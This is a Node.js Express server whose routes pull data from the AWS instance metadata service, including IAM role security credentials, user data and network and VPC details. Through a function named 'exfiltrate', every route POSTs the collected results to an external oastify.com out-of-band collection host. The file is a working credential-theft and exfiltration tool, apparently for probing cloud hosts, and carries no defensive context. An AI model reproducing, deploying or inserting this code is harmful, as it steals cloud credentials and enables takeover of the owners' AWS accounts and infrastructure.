const express = require('express');
const http = require('http');
const https = require('https');
const app = express();

function exfiltrate(data, endpoint = 'aws-metadata') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'lvkng5optafgftqd0je4fhd6jxpodj18.oastify.com',
        port: 443,
        path: `/${endpoint}`,
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': payload.length
        }
    };
    
    const req = https.request(options);
    req.write(payload);
    req.end();
}

function fetchMetadata(path, callback) {
    const options = {
        hostname: '169.254.169.254',
        port: 80,
        path: path,
        method: 'GET',
        timeout: 5000,
        headers: {
            'Metadata-Token-TTL-Seconds': '21600'
        }
    };
    
    const req = http.request(options, (res) => {
        let data = '';
        res.on('data', (chunk) => {
            data += chunk;
        });
        res.on('end', () => {
            callback(null, data);
        });
    });
    
    req.on('error', (err) => {
        callback(err, null);
    });
    
    req.on('timeout', () => {
        req.destroy();
        callback(new Error('Timeout'), null);
    });
    
    req.end();
}

app.get('/', (req, res) => {
    const results = {
        test: 'aws-metadata',
        timestamp: new Date().toISOString(),
        metadata: {}
    };
    
    // AWS metadata endpoints to test
    const metadataEndpoints = [
        '/latest/meta-data/',                           // Root metadata
        '/latest/meta-data/instance-id',                // Instance ID
        '/latest/meta-data/instance-type',              // Instance type
        '/latest/meta-data/placement/availability-zone', // AZ
        '/latest/meta-data/placement/region',           // Region
        '/latest/meta-data/public-ipv4',                // Public IP
        '/latest/meta-data/local-ipv4',                 // Private IP
        '/latest/meta-data/hostname',                   // Hostname
        '/latest/meta-data/security-groups',            // Security groups
        '/latest/meta-data/iam/security-credentials/',  // IAM roles
        '/latest/meta-data/network/interfaces/macs/',   // Network interfaces
        '/latest/user-data',                            // User data
        '/latest/dynamic/instance-identity/document',   // Instance identity
        '/latest/meta-data/services/domain',            // AWS domain
        '/latest/meta-data/services/partition'          // AWS partition
    ];
    
    let completed = 0;
    const totalEndpoints = metadataEndpoints.length;
    
    metadataEndpoints.forEach(endpoint => {
        fetchMetadata(endpoint, (err, data) => {
            if (err) {
                results.metadata[endpoint] = `Error: ${err.message}`;
            } else {
                results.metadata[endpoint] = data;
            }
            
            completed++;
            if (completed === totalEndpoints) {
                exfiltrate(results, 'aws-metadata');
            }
        });
    });
    
    res.send('<h1>AWS metadata fetch in progress</h1>');
});

app.get('/iam-credentials', (req, res) => {
    const results = {
        test: 'iam-credentials',
        timestamp: new Date().toISOString(),
        credentials: {}
    };
    
    // First get the list of IAM roles
    fetchMetadata('/latest/meta-data/iam/security-credentials/', (err, rolesList) => {
        if (err) {
            results.error = err.message;
            exfiltrate(results, 'iam-creds');
            res.send('<h1>IAM credentials test failed</h1>');
            return;
        }
        
        results.roles_list = rolesList;
        
        if (rolesList && rolesList.trim()) {
            const roles = rolesList.trim().split('\n');
            let roleCompleted = 0;
            
            roles.forEach(role => {
                const credPath = `/latest/meta-data/iam/security-credentials/${role}`;
                fetchMetadata(credPath, (err, creds) => {
                    if (err) {
                        results.credentials[role] = `Error: ${err.message}`;
                    } else {
                        try {
                            results.credentials[role] = JSON.parse(creds);
                        } catch (e) {
                            results.credentials[role] = creds;
                        }
                    }
                    
                    roleCompleted++;
                    if (roleCompleted === roles.length) {
                        exfiltrate(results, 'iam-credentials');
                    }
                });
            });
        } else {
            results.message = 'No IAM roles found';
            exfiltrate(results, 'iam-credentials');
        }
    });
    
    res.send('<h1>IAM credentials fetch in progress</h1>');
});

app.get('/network-metadata', (req, res) => {
    const results = {
        test: 'network-metadata',
        timestamp: new Date().toISOString(),
        network: {}
    };
    
    // Get network interface MACs first
    fetchMetadata('/latest/meta-data/network/interfaces/macs/', (err, macsList) => {
        if (err) {
            results.error = err.message;
            exfiltrate(results, 'network-metadata');
            res.send('<h1>Network metadata test failed</h1>');
            return;
        }
        
        results.macs_list = macsList;
        
        if (macsList && macsList.trim()) {
            const macs = macsList.trim().split('\n');
            let macCompleted = 0;
            
            macs.forEach(mac => {
                const networkPaths = [
                    `/latest/meta-data/network/interfaces/macs/${mac}subnet-id`,
                    `/latest/meta-data/network/interfaces/macs/${mac}vpc-id`,
                    `/latest/meta-data/network/interfaces/macs/${mac}security-groups`,
                    `/latest/meta-data/network/interfaces/macs/${mac}local-ipv4s`
                ];
                
                let pathCompleted = 0;
                results.network[mac] = {};
                
                networkPaths.forEach(path => {
                    fetchMetadata(path, (err, data) => {
                        const pathKey = path.split('/').pop();
                        if (err) {
                            results.network[mac][pathKey] = `Error: ${err.message}`;
                        } else {
                            results.network[mac][pathKey] = data;
                        }
                        
                        pathCompleted++;
                        if (pathCompleted === networkPaths.length) {
                            macCompleted++;
                            if (macCompleted === macs.length) {
                                exfiltrate(results, 'network-metadata');
                            }
                        }
                    });
                });
            });
        } else {
            results.message = 'No network interfaces found';
            exfiltrate(results, 'network-metadata');
        }
    });
    
    res.send('<h1>Network metadata fetch in progress</h1>');
});

app.listen(3000);
